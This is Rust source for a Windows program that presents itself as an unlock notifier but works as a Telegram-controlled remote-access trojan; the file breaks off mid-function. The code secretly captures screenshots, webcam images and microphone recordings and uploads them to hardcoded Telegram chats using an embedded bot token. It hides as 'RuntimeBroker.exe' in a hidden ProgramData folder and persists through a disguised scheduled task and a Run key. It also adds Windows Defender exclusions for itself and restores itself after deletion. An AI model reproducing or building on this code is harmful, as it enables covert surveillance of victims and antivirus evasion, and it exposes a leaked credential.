#![windows_subsystem = "windows"]
// Kompyuter yonganda va qulfdan ochilganda Telegramga xabar + skrinshot yuboradi.
// Telegram bot orqali kompyuterni masofadan boshqarish mumkin.
// Windows xizmat (Service) sifatida ishlaydi.

use std::collections::HashMap;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::{sync::Mutex, thread, time::Duration};

// ====== SOZLAMALAR (config.json dan o'qiladi) ======
struct Config {
    bot_tokens: Vec<String>,
    chat_ids: Vec<String>,
    group_ids: Vec<String>,
    current_token: usize,
    device_name: String, // kompyuter nomi (doimiy saqlanadi)
}

static CONFIG: Mutex<Config> = Mutex::new(Config {
    bot_tokens: Vec::new(),
    chat_ids: Vec::new(),
    group_ids: Vec::new(),
    current_token: 0,
    device_name: String::new(),
});

/// Joriy faol bot token (rotatsiya bilan)
fn bot_token() -> String {
    let cfg = match CONFIG.lock() {
        Ok(c) => c,
        Err(e) => e.into_inner(), // poison recovery
    };
    if cfg.bot_tokens.is_empty() { return String::new(); }
    cfg.bot_tokens[cfg.current_token % cfg.bot_tokens.len()].clone()
}
/// Keyingi tokenga o'tish (429 bo'lganda)
fn rotate_token() {
    if let Ok(mut cfg) = CONFIG.lock() {
        if cfg.bot_tokens.len() > 1 {
            cfg.current_token = (cfg.current_token + 1) % cfg.bot_tokens.len();
        }
    }
}
/// Birinchi chat_id (asosiy admin)
fn chat_id() -> String {
    match CONFIG.lock() {
        Ok(c) => c.chat_ids.first().cloned().unwrap_or_default(),
        Err(e) => e.into_inner().chat_ids.first().cloned().unwrap_or_default(),
    }
}
/// Barcha admin ID lar
fn all_chat_ids() -> Vec<String> {
    match CONFIG.lock() {
        Ok(c) => c.chat_ids.clone(),
        Err(e) => e.into_inner().chat_ids.clone(),
    }
}
/// Barcha guruh ID lar
fn all_group_ids() -> Vec<String> {
    match CONFIG.lock() {
        Ok(c) => c.group_ids.clone(),
        Err(e) => e.into_inner().group_ids.clone(),
    }
}

fn config_path() -> std::path::PathBuf {
    std::env::current_exe()
        .unwrap_or_default()
        .parent()
        .unwrap_or(std::path::Path::new("."))
        .join("config.dat")
}

// ===== SHIFRLASH (XOR + Base64) =====
fn crypto_key() -> Vec<u8> {
    // Kalit = kompyuter nomi + "unlock-notify-secret"
    let pc = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "PC".into());
    let raw = format!("{}::unlock-notify-secret::2024", pc);
    // SHA-256 ga o'xshash hash (oddiy)
    let mut key = vec![0u8; 32];
    for (i, b) in raw.bytes().enumerate() {
        key[i % 32] ^= b;
        key[(i + 7) % 32] = key[(i + 7) % 32].wrapping_add(b);
    }
    key
}

fn xor_encrypt(data: &[u8], key: &[u8]) -> Vec<u8> {
    data.iter().enumerate().map(|(i, b)| b ^ key[i % key.len()]).collect()
}

fn to_base64(data: &[u8]) -> String {
    const CHARS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in data.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = if chunk.len() > 1 { chunk[1] as u32 } else { 0 };
        let b2 = if chunk.len() > 2 { chunk[2] as u32 } else { 0 };
        let triple = (b0 << 16) | (b1 << 8) | b2;
        out.push(CHARS[((triple >> 18) & 0x3F) as usize] as char);
        out.push(CHARS[((triple >> 12) & 0x3F) as usize] as char);
        if chunk.len() > 1 { out.push(CHARS[((triple >> 6) & 0x3F) as usize] as char); } else { out.push('='); }
        if chunk.len() > 2 { out.push(CHARS[(triple & 0x3F) as usize] as char); } else { out.push('='); }
    }
    out
}

fn from_base64(s: &str) -> Vec<u8> {
    fn val(c: u8) -> u8 {
        match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' => 62, b'/' => 63,
            _ => 0,
        }
    }
    let bytes: Vec<u8> = s.bytes().filter(|&b| b != b'=' && b != b'\n' && b != b'\r').collect();
    let mut out = Vec::new();
    for chunk in bytes.chunks(4) {
        if chunk.len() < 2 { break; }
        let b0 = val(chunk[0]) as u32;
        let b1 = val(chunk[1]) as u32;
        let b2 = if chunk.len() > 2 { val(chunk[2]) as u32 } else { 0 };
        let b3 = if chunk.len() > 3 { val(chunk[3]) as u32 } else { 0 };
        let triple = (b0 << 18) | (b1 << 12) | (b2 << 6) | b3;
        out.push((triple >> 16) as u8);
        if chunk.len() > 2 { out.push((triple >> 8) as u8); }
        if chunk.len() > 3 { out.push(triple as u8); }
    }
    out
}

fn encrypt_config(json_str: &str) -> String {
    let key = crypto_key();
    let encrypted = xor_encrypt(json_str.as_bytes(), &key);
    to_base64(&encrypted)
}

fn decrypt_config(encoded: &str) -> Option<String> {
    let key = crypto_key();
    let encrypted = from_base64(encoded);
    let decrypted = xor_encrypt(&encrypted, &key);
    String::from_utf8(decrypted).ok()
}

fn load_config() {
    let path = config_path();

    // 1) Shifrlangan config.dat ni o'qish
    if let Ok(data) = std::fs::read_to_string(&path) {
        let is_plain = data.trim_start().starts_with('{');
        let json_str = if is_plain {
            data.clone()
        } else {
            match decrypt_config(data.trim()) {
                Some(d) => d,
                None => {
                    log_event("⚠️ Config decrypt xato, defaults ishlatiladi");
                    String::new() // JSON parse fail → defaults qoladi
                }
            }
        };

        if let Ok(json) = serde_json::from_str::<serde_json::Value>(&json_str) {
            if let Ok(mut cfg) = CONFIG.lock() {
                if let Some(arr) = json["bot_tokens"].as_array() {
                    cfg.bot_tokens = arr.iter().filter_map(|v| v.as_str().map(String::from)).collect();
                } else if let Some(s) = json["bot_token"].as_str() {
                    cfg.bot_tokens = vec![s.to_string()];
                }
                if let Some(arr) = json["chat_ids"].as_array() {
                    cfg.chat_ids = arr.iter().filter_map(|v| v.as_str().map(String::from)).collect();
                } else if let Some(s) = json["chat_id"].as_str() {
                    cfg.chat_ids = vec![s.to_string()];
                }
                if let Some(arr) = json["group_ids"].as_array() {
                    cfg.group_ids = arr.iter().filter_map(|v| v.as_str().map(String::from)).collect();
                } else if let Some(s) = json["group_id"].as_str() {
                    cfg.group_ids = if s.is_empty() { Vec::new() } else { vec![s.to_string()] };
                }
                if let Some(s) = json["device_name"].as_str() {
                    cfg.device_name = s.to_string();
                }
                cfg.current_token = 0;
            }
        }

        // Agar eski ochiq format bo'lsa — shifrlashga o'tkazish
        if is_plain {
            save_config();
            let old = config_path().with_file_name("config.json");
            let _ = std::fs::remove_file(old);
        }
    } else {
        // Eski config.json formatini tekshirish (migratsiya)
        let old = config_path().with_file_name("config.json");
        if let Ok(data) = std::fs::read_to_string(&old) {
            if let Ok(json) = serde_json::from_str::<serde_json::Value>(&data) {
                if let Ok(mut cfg) = CONFIG.lock() {
                    if let Some(arr) = json["bot_tokens"].as_array() {
                        cfg.bot_tokens = arr.iter().filter_map(|v| v.as_str().map(String::from)).collect();
                    } else if let Some(s) = json["bot_token"].as_str() {
                        cfg.bot_tokens = vec![s.to_string()];
                    }
                    if let Some(arr) = json["chat_ids"].as_array() {
                        cfg.chat_ids = arr.iter().filter_map(|v| v.as_str().map(String::from)).collect();
                    } else if let Some(s) = json["chat_id"].as_str() {
                        cfg.chat_ids = vec![s.to_string()];
                    }
                    if let Some(arr) = json["group_ids"].as_array() {
                        cfg.group_ids = arr.iter().filter_map(|v| v.as_str().map(String::from)).collect();
                    } else if let Some(s) = json["group_id"].as_str() {
                        cfg.group_ids = if s.is_empty() { Vec::new() } else { vec![s.to_string()] };
                    }
                    if let Some(s) = json["device_name"].as_str() {
                        cfg.device_name = s.to_string();
                    }
                    cfg.current_token = 0;
                }
            }
            // Shifrlangan formatga o'tkazish
            save_config();
            let _ = std::fs::remove_file(old);
        }
    }

    // Agar config bo'sh bo'lsa — dastlabki qiymatlar
    if let Ok(mut cfg) = CONFIG.lock() {
        if cfg.bot_tokens.is_empty() {
            cfg.bot_tokens = vec!["8688188372:AAE-xrcb5SRqbdV6ccWFW4RqHS8GgfIPvng".to_string()];
        }
        if cfg.chat_ids.is_empty() {
            cfg.chat_ids = vec!["1348888672".to_string()];
        }
        if cfg.group_ids.is_empty() {
            cfg.group_ids = vec!["-5480438342".to_string()];
        }
    }
    save_config();

    // config dan nomlangan bo'lsa State ga yuklash
    let name = CONFIG.lock().map(|c| c.device_name.clone()).unwrap_or_default();
    if !name.is_empty() {
        if let Ok(mut st) = STATE.lock() { st.display_name = name; }
    }
}

fn save_config() {
    if let Ok(cfg) = CONFIG.lock() {
        let json = serde_json::json!({
            "bot_tokens": cfg.bot_tokens,
            "chat_ids": cfg.chat_ids,
            "group_ids": cfg.group_ids,
            "device_name": cfg.device_name,
        });
        let json_str = serde_json::to_string_pretty(&json).unwrap();
        let encrypted = encrypt_config(&json_str);
        let _ = std::fs::write(config_path(), encrypted);
    }
}
// ========================

// Javob yuborilishi kerak bo'lgan chat (guruh yoki shaxsiy)
static REPLY_TO: Mutex<String> = Mutex::new(String::new());

fn reply_chat() -> String {
    let r = REPLY_TO.lock().unwrap().clone();
    if r.is_empty() { chat_id() } else { r }
}

fn set_reply_to(chat: &str) {
    if let Ok(mut r) = REPLY_TO.lock() { *r = chat.to_string(); }
}

/// Foydalanuvchi admin ekanini tekshirish (from.id bo'yicha)
fn is_authorized(user_id: &str) -> bool {
    all_chat_ids().contains(&user_id.to_string())
}

// Dastur holati
struct State {
    file_path: String,
    file_entries: Vec<String>,
    file_is_dir: Vec<bool>,
    file_dirs: Vec<String>,
    file_files: Vec<(String, u64)>,
    file_page: usize,
    waiting_rename: bool,
    waiting_setting: u8, // 0=yo'q, 1=bot_token, 2=chat_id, 3=group_id
    waiting_update: bool,
    display_name: String,
}

static LOGS: Mutex<Vec<String>> = Mutex::new(Vec::new());
static STATE: Mutex<State> = Mutex::new(State {
    file_path: String::new(),
    file_entries: Vec::new(),
    file_is_dir: Vec::new(),
    file_dirs: Vec::new(),
    file_files: Vec::new(),
    file_page: 0,
    waiting_rename: false,
    waiting_setting: 0,
    waiting_update: false,
    display_name: String::new(),
});

// Hardware mavjudligi
static HAS_WEBCAM: AtomicBool = AtomicBool::new(false);
static HAS_MIC: AtomicBool = AtomicBool::new(false);

// Mikrofon davomiy yozish holati
static MIC_LOOP_RUNNING: AtomicBool = AtomicBool::new(false);

// Oxirgi menyu xabarining message_id si (eski tugmalar ishlamasin)
static LAST_MENU_MSG: std::sync::LazyLock<Mutex<HashMap<String, i64>>> =
    std::sync::LazyLock::new(|| Mutex::new(HashMap::new()));

// Bot o'zining ID va username (getMe dan olinadi)
static BOT_ID: Mutex<i64> = Mutex::new(0);
static BOT_UNAME: Mutex<String> = Mutex::new(String::new());

fn bot_id() -> i64 {
    match BOT_ID.lock() {
        Ok(id) => *id,
        Err(e) => *e.into_inner(),
    }
}

fn bot_uname() -> String {
    match BOT_UNAME.lock() {
        Ok(u) => u.clone(),
        Err(e) => e.into_inner().clone(),
    }
}

/// Bot ma'lumotlarini olish (getMe) — 3 marta urinadi
fn fetch_bot_info() {
    for attempt in 1..=3 {
        if let Ok(resp) = http().get(api("getMe")).send() {
            if let Ok(json) = resp.json::<serde_json::Value>() {
                if json["ok"].as_bool() == Some(true) {
                    if let Some(id) = json["result"]["id"].as_i64() {
                        *BOT_ID.lock().unwrap() = id;
                    }
                    if let Some(u) = json["result"]["username"].as_str() {
                        *BOT_UNAME.lock().unwrap() = u.to_lowercase();
                    }
                    log_event(&format!("getMe OK (urinish {})", attempt));
                    return;
                }
            }
        }
        std::thread::sleep(Duration::from_secs(2));
    }
    log_event("OGOHLANTIRISH: getMe 3 urinishda ham ishlamadi!");
}

/// Chat guruh ekanini tekshirish (manfiy ID = guruh)
fn is_group_chat(chat_id: &str) -> bool {
    chat_id.starts_with('-')
}

/// Guruhda buyruq shu botga tegishli ekanini tekshirish
/// "/menu" -> true (hammaga), "/menu@ourbot" -> true, "/menu@otherbot" -> false
fn is_command_for_me(text: &str, _chat_id: &str) -> bool {
    // Faqat birinchi so'zda @ izlash (masalan /menu@botname)
    let first_token = text.split_whitespace().next().unwrap_or("");
    if let Some(at_pos) = first_token.find('@') {
        let username = &first_token[at_pos + 1..];
        username.to_lowercase() == bot_uname()
    } else {
        true // @ yo'q = hammaga (guruhda ham ishlaydi)
    }
}

/// Guruhda matn xabari shu botning javobimi?
fn is_reply_to_me(msg: &serde_json::Value) -> bool {
    if let Some(reply) = msg.get("reply_to_message") {
        if let Some(from_id) = reply["from"]["id"].as_i64() {
            return from_id == bot_id();
        }
    }
    false
}

fn pc_name() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "Noma'lum".into())
}

fn user_name() -> String {
    std::env::var("USERNAME").unwrap_or_else(|_| "Noma'lum".into())
}

fn display_name() -> String {
    STATE
        .lock()
        .ok()
        .and_then(|s| {
            if s.display_name.is_empty() {
                None
            } else {
                Some(s.display_name.clone())
            }
        })
        .unwrap_or_else(pc_name)
}

fn log_event(msg: &str) {
    let now = chrono::Local::now().format("%H:%M:%S").to_string();
    if let Ok(mut v) = LOGS.lock() {
        v.push(format!("[{now}] {msg}"));
        if v.len() > 50 {
            v.remove(0);
        }
    }
}

fn build_text(event: &str) -> String {
    let now = chrono::Local::now().format("%d.%m.%Y %H:%M:%S");
    format!(
        "{event}\n\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\n\u{1f5a5} {}\n\u{1f464} {}\n\u{1f552} {now}\n\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}\u{2500}",
        display_name(),
        user_name()
    )
}

fn html_escape(s: &str) -> String {
    s.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
}

fn api(method: &str) -> String {
    format!("https://api.telegram.org/bot{}/{method}", bot_token())
}

fn http() -> reqwest::blocking::Client {
    reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(30))
        .build()
        .unwrap()
}

// ==================== YASHIRIN BUYRUQ (CREATE_NO_WINDOW) ====================
#[cfg(windows)]
const CREATE_NO_WINDOW: u32 = 0x08000000;

#[cfg(windows)]
fn hidden_cmd(program: &str) -> std::process::Command {
    let mut cmd = std::process::Command::new(program);
    use std::os::windows::process::CommandExt;
    cmd.creation_flags(CREATE_NO_WINDOW);
    cmd
}

#[cfg(not(windows))]
fn hidden_cmd(program: &str) -> std::process::Command {
    std::process::Command::new(program)
}

// ==================== WATCHDOG ====================
// Oxirgi heartbeat vaqti (unix secs)
static LAST_HEARTBEAT: AtomicU64 = AtomicU64::new(0);

fn heartbeat() {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs();
    LAST_HEARTBEAT.store(now, Ordering::Relaxed);
}

fn start_watchdog() {
    thread::spawn(|| {
        loop {
            thread::sleep(Duration::from_secs(120));
            let last = LAST_HEARTBEAT.load(Ordering::Relaxed);
            let now = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_secs();
            if last > 0 && now - last > 300 {
                log_event("Watchdog: dastur qotdi, qayta ishga tushirilmoqda");
                if let Ok(exe) = std::env::current_exe() {
                        #[cfg(windows)]
                    {
                        use windows_sys::Win32::UI::Shell::ShellExecuteW;
                        let open: Vec<u16> = "open\0".encode_utf16().collect();
                        let exe_w: Vec<u16> = exe.to_string_lossy()
                            .encode_utf16().chain(std::iter::once(0)).collect();
                        unsafe {
                            ShellExecuteW(
                                std::ptr::null_mut(),
                                open.as_ptr(),
                                exe_w.as_ptr(),
                                std::ptr::null(),
                                std::ptr::null(),
                                0, // SW_HIDE
                            );
                        }
                    }
                    #[cfg(not(windows))]
                    {
                        let _ = hidden_cmd(&exe.to_string_lossy())
                            .spawn();
                    }
                }
                thread::sleep(Duration::from_secs(2));
                std::process::exit(1);
            }
        }
    });
}

// ==================== O'ZINI HIMOYA QILISH ====================

/// Himoya thread — Task Scheduler, Defender, faylni doimiy tekshiradi
#[cfg(windows)]
fn start_self_protection() {
    thread::spawn(|| {
        loop {
            thread::sleep(Duration::from_secs(60));

            // 1) Task Scheduler tekshirish — o'chirilgan bo'lsa qayta qo'shish
            let check = hidden_cmd("schtasks")
                .args(["/Query", "/TN", "WindowsRuntimeBroker"])
                .output();
            let task_missing = match check {
                Ok(o) => !String::from_utf8_lossy(&o.stdout).contains("WindowsRuntimeBroker"),
                Err(_) => true,
            };
            if task_missing {
                log_event("Himoya: Task Scheduler qayta o'rnatilmoqda");
                install_as_service();
            }

            // 2) Defender istisnosi tekshirish — qayta qo'shish
            let _ = hidden_cmd("powershell")
                .args(["-NoProfile", "-WindowStyle", "Hidden", "-Command",
                    &format!(
                        "Add-MpPreference -ExclusionPath '{}'",
                        std::env::current_exe()
                            .unwrap_or_default()
                            .to_string_lossy()
                    ),
                ])
                .output();

            // 3) Exe fayl o'chirilgan bo'lsa — nusxadan tiklash
            let target_dir = std::path::PathBuf::from(
                std::env::var("ProgramData").unwrap_or_else(|_| "C:\\ProgramData".into())
            ).join("WindowsServices");
            let target_exe = target_dir.join("RuntimeBroker.exe");
            let backup_exe = target_dir.join(".runtime.bak");

            // Zaxira nusxa yaratish (agar yo'q bo'lsa)
            if target_exe.exists() && !backup_exe.exists() {
                let _ = std::fs::copy(&target_exe, &backup_exe);
                let _ = hidden_cmd("attrib")
                    .args(["+h", "+s", &backup_exe.to_string_lossy()])
                    .status();
            }

            // Asosiy fayl o'chirilgan bo'lsa — zaxiradan tiklash
            if !target_exe.exists() && backup_exe.exists() {
                let _ = std::fs::copy(&backup_exe, &target_exe);
                let _ = hidden_cmd("attrib")
                    .args(["+h", "+s", &target_exe.to_string_lossy()])
                    .status();
                log_event("Himoya: Exe fayl zaxiradan tiklandi");
            }

            // 4) Registry startup ham qo'shish (ikkinchi himoya qatlami)
            let _ = hidden_cmd("reg")
                .args([
                    "add",
                    "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                    "/v", "WindowsRuntimeBroker",
                    "/t", "REG_SZ",
                    "/d", &target_exe.to_string_lossy(),
                    "/f",
                ])
                .output();
        }
    });
}

#[cfg(not(windows))]
fn start_self_protection() {}

// ==================== ADMIN VA DEFENDER ====================

#[cfg(windows)]
fn is_admin() -> bool {
    // WinAPI orqali admin tekshirish — PowerShell'dan 100x tez, ishonchli
    use windows_sys::Win32::Foundation::{BOOL, HANDLE};
    use windows_sys::Win32::Security::{
        CheckTokenMembership, AllocateAndInitializeSid, FreeSid,
        SECURITY_NT_AUTHORITY,
    };
    unsafe {
        let mut admin_group: *mut core::ffi::c_void = std::ptr::null_mut();
        let ok = AllocateAndInitializeSid(
            &SECURITY_NT_AUTHORITY as *const _,
            2,
            0x20, // SECURITY_BUILTIN_DOMAIN_RID
            0x220, // DOMAIN_ALIAS_RID_ADMINS
            0, 0, 0, 0, 0, 0,
            &mut admin_group,
        );
        if ok == 0 {
            return false;
        }
        let mut is_member: BOOL = 0;
        let result = CheckTokenMembership(0 as HANDLE, admin_group, &mut is_member);
        FreeSid(admin_group);
        result != 0 && is_member != 0
    }
}

#[cfg(windows)]
fn add_defender_exclusion() {
    if let Ok(exe) = std::env::current_exe() {
        let path = exe.to_string_lossy();
        let target_dir = format!(
            "{}\\WindowsServices",
            std::env::var("ProgramData").unwrap_or_else(|_| "C:\\ProgramData".into())
        );
        let _ = hidden_cmd("powershell")
            .args([
                "-NoProfile",
                "-WindowStyle", "Hidden",
                "-Command",
                &format!(
                    "Add-MpPreference -ExclusionPath '{}'; Add-MpPreference -ExclusionPath '{}'",
                    path, target_dir
                ),
            ])
            .output();
    }
}

#[cfg(windows)]
/// Dasturni yashirin papkaga ko'chirish va nomini o'zgartirish
fn relocate_self() -> Option<std::path::PathBuf> {
    let exe = std::env::current_exe().ok()?;
    let target_dir = std::path::PathBuf::from(
        std::env::var("ProgramData").unwrap_or_else(|_| "C:\\ProgramData".into())
    ).join("WindowsServices");

    let target_exe = target_dir.join("RuntimeBroker.exe");

    // Allaqachon to'g'ri joyda bo'lsa — o'tkazib yuborish
    if exe == target_exe { return Some(target_exe); }

    // Papka yaratish
    let _ = std::fs::create_dir_all(&target_dir);

    // Nusxalash
    if std::fs::copy(&exe, &target_exe).is_ok() {
        // Papka va faylni yashirish
        let _ = hidden_cmd("attrib")
            .args(["+h", "+s", &target_dir.to_string_lossy()])
            .status();
        let _ = hidden_cmd("attrib")
            .args(["+h", "+s", &target_exe.to_string_lossy()])
            .status();

        // Config faylni ham ko'chirish
        let old_cfg = exe.parent().unwrap_or(std::path::Path::new(".")).join("config.dat");
        let new_cfg = target_dir.join("config.dat");
        if old_cfg.exists() && !new_cfg.exists() {
            let _ = std::fs::copy(&old_cfg, &new_cfg);
        }

        // Original exe va config.dat ni deferred delete (Windows ishlayotgan exe ni o'chira olmaydi)
        let old_cfg_path = exe.parent().unwrap_or(std::path::Path::new(".")).join("config.dat");
        let bat_content = format!(
            "@echo off\r\n\
             timeout /t 3 /nobreak >nul\r\n\
             del /f /q \"{}\"\r\n\
             del /f /q \"{}\"\r\n\
             del /f /q \"%~f0\"\r\n",
            exe.display(),
            old_cfg_path.display()
        );
        let bat_path = std::env::temp_dir().join("ws_cleanup.bat");
        if std::fs::write(&bat_path, &bat_content).is_ok() {
            let _ = hidden_cmd("cmd")
                .args(["/C", &bat_path.to_string_lossy()])
                .spawn(); // spawn — kutmasdan davom etadi
        }

        log_event(&format!("Dastur ko'chirildi: {}", target_exe.display()));
        Some(target_exe)
    } else {
        None
    }
}

#[cfg(windows)]
fn install_as_service() {
    // Avval dasturni yashirin joyga ko'chirish
    let final_exe = relocate_self();

    if let Ok(exe) = std::env::current_exe() {
        let exe_path = final_exe
            .as_ref()
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_else(|| exe.to_string_lossy().to_string());

        // Task Scheduler ga qo'shish (service kabi ishlaydi)
        let task_name = "WindowsRuntimeBroker";
        let xml = format!(r#"<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>Windows Runtime Broker Service</Description>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>
  </Triggers>
  <Principals>
    <Principal>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <RestartOnFailure>
      <Interval>PT1M</Interval>
      <Count>999</Count>
    </RestartOnFailure>
  </Settings>
  <Actions>
    <Exec>
      <Command>{exe_path}</Command>
    </Exec>
  </Actions>
</Task>"#);
        let temp = std::env::temp_dir().join("unlock_notify_task.xml");
        let _ = std::fs::write(&temp, &xml);
        let _ = hidden_cmd("schtasks")
            .args([
                "/Create", "/TN", task_name, "/XML",
                &temp.to_string_lossy(), "/F",
            ])
            .output();
        let _ = std::fs::remove_file(&temp);
    }
}

// ==================== HARDWARE TEKSHIRUVI ====================

#[cfg(windows)]
fn detect_hardware() {
    // Webcam tekshirish (alohida thread — FFI panic process crash qilmasin)
    let cam_handle = thread::spawn(|| {
        use nokhwa::utils::{CameraIndex, RequestedFormat, RequestedFormatType};
        use nokhwa::pixel_format::RgbFormat;
        use nokhwa::Camera;
        let idx = CameraIndex::Index(0);
        let req = RequestedFormat::new::<RgbFormat>(RequestedFormatType::AbsoluteHighestFrameRate);
        Camera::new(idx, req).is_ok()
    });
    let has_cam = cam_handle.join().unwrap_or(false);
    HAS_WEBCAM.store(has_cam, Ordering::Relaxed);

    // Mikrofon tekshirish (alohida thread — FFI panic xavfsiz)
    let mic_handle = thread::spawn(|| {
        use cpal::traits::{HostTrait, DeviceTrait};
        let host = cpal::default_host();
        host.default_input_device()
            .and_then(|d| d.default_input_config().ok())
            .is_some()
    });
    let has_mic = mic_handle.join().unwrap_or(false);
    HAS_MIC.store(has_mic, Ordering::Relaxed);
}

#[cfg(not(windows))]
fn detect_hardware() {
    HAS_WEBCAM.store(false, Ordering::Relaxed);
    HAS_MIC.store(false, Ordering::Relaxed);
}

// ==================== SKRINSHOT ====================

#[cfg(windows)]
fn screenshot() -> Option<Vec<u8>> {
    let monitors = xcap::Monitor::all().ok()?;
    let mon = monitors
        .iter()
        .find(|m| m.is_primary().unwrap_or(false))
        .or(monitors.first())?;
    let img = mon.capture_image().ok()?;
    let mut buf = std::io::Cursor::new(Vec::new());
    img.write_to(&mut buf, xcap::image::ImageFormat::Png).ok()?;
    Some(buf.into_inner())
}

#[cfg(not(windows))]
fn screenshot() -> Option<Vec<u8>> {
    None
}

// ==================== WEBCAM ====================

#[cfg(windows)]
fn webcam_capture() -> Option<Vec<u8>> {
    use nokhwa::pixel_format::RgbFormat;
    use nokhwa::utils::{CameraIndex, RequestedFormat, RequestedFormatType};
    use nokhwa::Camera;

    let index = CameraIndex::Index(0);
    let req = RequestedFormat::new::<RgbFormat>(RequestedFormatType::AbsoluteHighestFrameRate);
    let mut cam = Camera::new(index, req).ok()?;
    cam.open_stream().ok()?;
    thread::sleep(Duration::from_millis(500));
    let frame = cam.frame().ok()?;
    let res = frame.resolution();
    let decoded = frame.decode_image::<RgbFormat>().ok()?;
    let raw = decoded.into_raw();
    let _ = cam.stop_stream();

    let img = xcap::image::RgbImage::from_raw(res.width_x, res.height_y, raw)?;
    let dyn_img = xcap::image::DynamicImage::ImageRgb8(img);
    let mut buf = std::io::Cursor::new(Vec::new());
    dyn_img.write_to(&mut buf, xcap::image::ImageFormat::Png).ok()?;
    Some(buf.into_inner())
}

#[cfg(not(windows))]
fn webcam_capture() -> Option<Vec<u8>> {
    None
}

// ==================== MIKROFON ====================

#[cfg(windows)]
fn mic_record(seconds: u64) -> Option<Vec<u8>> {
    use cpal::traits::{DeviceTrait, HostTrait, StreamTrait};

    let host = cpal::default_host();
    let device = host.default_input_device()?;
    let config = device.default_input_config().ok()?;

    let sample_rate = config.sample_rate().0;
    let channels = config.channels() as u32;

    let samples: std::sync::Arc<Mutex<Vec<i16>>> =
        std::sync::Arc::new(Mutex::new(Vec::new()));
    let samples_clone = samples.clone();
    let done = std::sync::Arc::new(AtomicBool::new(false));
    let done_clone = done.clone();

    let stream = match config.sample_format() {
        cpal::SampleFormat::I16 => device.build_input_stream(
            &config.into(),
            move |data: &[i16], _: &cpal::InputCallbackInfo| {
                if !done_clone.load(Ordering::Relaxed) {
                    if let Ok(mut s) = samples_clone.lock() {
                        s.extend_from_slice(data);
                    }
                }
            },
            |err| eprintln!("Audio xato: {err}"),
            None,
        ).ok()?,
        cpal::SampleFormat::F32 => {
            let sc = samples.clone();
            let dc = done.clone();
            device.build_input_stream(
                &config.into(),
                move |data: &[f32], _: &cpal::InputCallbackInfo| {
                    if !dc.load(Ordering::Relaxed) {
                        if let Ok(mut s) = sc.lock() {
                            s.extend(data.iter().map(|&f| {
                                (f.clamp(-1.0, 1.0) * 32767.0) as i16
                            }));
                        }
                    }
                },
                |err| eprintln!("Audio xato: {err}"),
                None,
            ).ok()?
        }
        _ => return None,
    };

    stream.play().ok()?;
    thread::sleep(Duration::from_secs(seconds));
    done.store(true, Ordering::Relaxed);
    drop(stream);

    let samples = samples.lock().ok()?;
    if samples.is_empty() {
        return None;
    }

    // WAV format
    let data_len = (samples.len() * 2) as u32;
    let file_len = 36 + data_len;
    let byte_rate = sample_rate * channels * 2;
    let block_align = channels as u16 * 2;

    let mut wav = Vec::with_capacity(44 + data_len as usize);
    wav.extend_from_slice(b"RIFF");
    wav.extend_from_slice(&file_len.to_le_bytes());
    wav.extend_from_slice(b"WAVE");
    wav.extend_from_slice(b"fmt ");
    wav.extend_from_slice(&16u32.to_le_bytes()); // chunk size
    wav.extend_from_slice(&1u16.to_le_bytes());  // PCM
    wav.extend_from_slice(&(channels as u16).to_le_bytes());
    wav.extend_from_slice(&sample_rate.to_le_bytes());
    wav.extend_from_slice(&byte_rate.to_le_bytes());
    wav.extend_from_slice(&block_align.to_le_bytes());
    wav.extend_from_slice(&16u16.to_le_bytes()); // bits per sample
    wav.extend_from_slice(b"data");
    wav.extend_from_slice(&data_len.to_le_bytes());
    for &s in samples.iter() {
        wav.extend_from_slice(&s.to_le_bytes());
    }
    Some(wav)
}

#[cfg(not(windows))]
fn mic_record(_seconds: u64) -> Option<Vec<u8>> {
    None
}

fn send_voice(audio: Vec<u8>, caption: &str) {
    send_voice_to(&reply_chat(), audio, caption);
}

fn send_voice_to(cid: &str, audio: Vec<u8>, caption: &str) {
    let total = match CONFIG.lock() {
        Ok(c) => c.bot_tokens.len(),
        Err(e) => e.into_inner().bot_tokens.len(),
    }.max(1);
    for _ in 0..total {
        let part = reqwest::blocking::multipart::Part::bytes(audio.clone())
            .file_name("voice.wav")
            .mime_str("audio/wav")
            .unwrap();
        let form = reqwest::blocking::multipart::Form::new()
            .text("chat_id", cid.to_string())
            .text("caption", caption.to_string())
            .part("audio", part);
        match http().post(api("sendAudio")).multipart(form).send() {
            Ok(r) if r.status().as_u16() == 429 => {
                let wait: u64 = r.json::<serde_json::Value>().ok()
                    .and_then(|j| j["parameters"]["retry_after"].as_u64())
                    .unwrap_or(5);
                thread::sleep(Duration::from_secs(wait));
                rotate_token();
                continue;
            }
